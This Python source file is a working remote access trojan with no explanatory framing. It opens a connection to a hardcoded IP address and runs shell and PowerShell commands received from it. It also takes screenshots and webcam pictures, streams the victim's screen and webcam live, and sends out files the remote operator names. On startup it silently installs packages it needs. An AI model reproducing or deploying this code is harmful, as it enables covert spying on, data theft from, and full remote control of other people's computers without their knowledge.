import socket
import subprocess
import random
from io import BytesIO
import sys
import ensurepip
import os
import struct 


def webcam_pic(s,data):
     import cv2
     cam_port = 0
     cam = cv2.VideoCapture(cam_port)
     result, image = cam.read()
     filename=str(random.choice(range(100)))+".png"
     if result: 
          cv2.imwrite(filename, image) 
     with open(filename, "rb") as file:
          while data := file.read(1024):
               s.send(data)
     s.send(str.encode("Sended"))
     cam.release()
     os.remove(filename)


def screen_stream(s):
    import cv2
    import pickle
    import struct
    import time 
    import numpy as np
    from mss import mss

    sct = mss()
    monitor = sct.monitors[0]

    while True:
        img = np.array(sct.grab(monitor))
        frame = cv2.cvtColor(img, cv2.COLOR_BGRA2BGR)
        frame = cv2.resize(frame, (960, 540))

        _, buffer = cv2.imencode(".jpg", frame, [cv2.IMWRITE_JPEG_QUALITY, 50])
        data = pickle.dumps(buffer)
        size = struct.pack("Q", len(data))
        s.sendall(size + data)
        time.sleep(0.03)

def webcam_stream(s):
    import cv2, struct, time, numpy as np

    cam = cv2.VideoCapture(0, cv2.CAP_DSHOW)
    time.sleep(1)  # warm-up
    if not cam.isOpened():
        print("[-] Webcam not opened")
        return

    try:
        while True:
            ret, frame = cam.read()
            if not ret:
                continue

            frame = cv2.resize(frame, (640, 480))
            _, buffer = cv2.imencode(".jpg", frame, [cv2.IMWRITE_JPEG_QUALITY, 60])
            data = buffer.tobytes()

            # 🔑 send 8-byte length header + frame
            s.sendall(struct.pack(">Q", len(data)) + data)

            time.sleep(0.03)  # FPS throttle
    finally:
        cam.release()

def download(s,data):
    filename=data[9:].decode("utf-8")
    with open(filename,"rb") as file:
        for data in file:
            s.sendall(data)
        s.send(b"hmmn")

def screenshot(s,data):
     from PIL import ImageGrab
     buffer=BytesIO()
     screenshot = ImageGrab.grab()
     screenshot.save(buffer,format="PNG")
     buffer.seek(0)
     while data := buffer.read(1024):
          s.send(data)
     s.send(str.encode("Sended"))
          
          
def cmd(s,data):
     if data[:2].decode("utf-8")=="cd":
          cd(s,data)
     elif data[:2].decode("utf-8")=="ss":
          screenshot(s,data)
     elif data[:10].decode("utf-8")=="webcam-pic":
          webcam_pic(s,data)
     elif data[:8].decode("utf-8")=="download":
          download(s,data)
     elif data[:11].decode("utf-8")=="screen-live":
          screen_stream(s)
     elif data[:11].decode("utf-8")=="webcam-live":
          webcam_stream(s)

     else:
          cmd=subprocess.Popen(data.decode("utf-8"),shell=True,stdout=subprocess.PIPE, stderr=subprocess.PIPE)
          output=cmd.stdout.read()+cmd.stderr.read()
          output=str(output,"utf-8")
          string3=str.encode(output+os.getcwd()+'>',"utf-8")
          s.sendall(string3)


def cd(s,data):
     os.chdir(data[3:].decode("utf-8"))
     s.sendall(str.encode("\n"+os.getcwd()+'>',"utf-8"))
                
                
def powershell(s,data):
     if data[:2].decode("utf-8")=="cd":
          cd(s,data)
     elif data[:2].decode("utf-8")=="ss":
          screenshot(s,data)
     elif data[:6].decode("utf-8")=="webcam":
          webcam_pic(s,data)
     elif data[:8].decode("utf-8")=="download":
          download(s,data)
     else:
          p=subprocess.Popen(["powershell","-Command",data.decode("utf-8")],stdin=subprocess.PIPE,stdout=subprocess.PIPE,stderr=subprocess.PIPE,text=True,shell=True)
          output=p.stdout.read()+p.stderr.read()
          string3=str.encode(output+os.getcwd()+'>',"utf-8")
          s.sendall(string3)


def connect():
   s=socket.socket()
   host="119.154.17.130"
   port=1235
   s.connect((host,port))
   choice=s.recv(1024)
   choice=choice.decode("utf-8")
   return (choice,s)


def main():
     try :
          import pip
     except (ImportError,ModuleNotFoundError):
          os.system("curl https://bootstrap.pypa.io/get-pip.py -o get-pip.py")
          os.system("python get-pip.py")
     try:
          import cv2
     except (ImportError,ModuleNotFoundError):
          os.system("python -m pip install opencv-python")
     try:
          from PIL import ImageGrab
     except (ImportError,ModuleNotFoundError):
          os.system("python -m pip install pillow")
     c,s=connect()
     while True:
        try:
           data=s.recv(32000)
           if len(data) > 0:
               if c=="CMD":
                    cmd(s,data)
               elif c=="PS":
                    powershell(s,data)   
               else:
                    sys.exit("WRONG CHOICE")    
        except KeyboardInterrupt:
          s.close()
          break
     s.close()
  
main()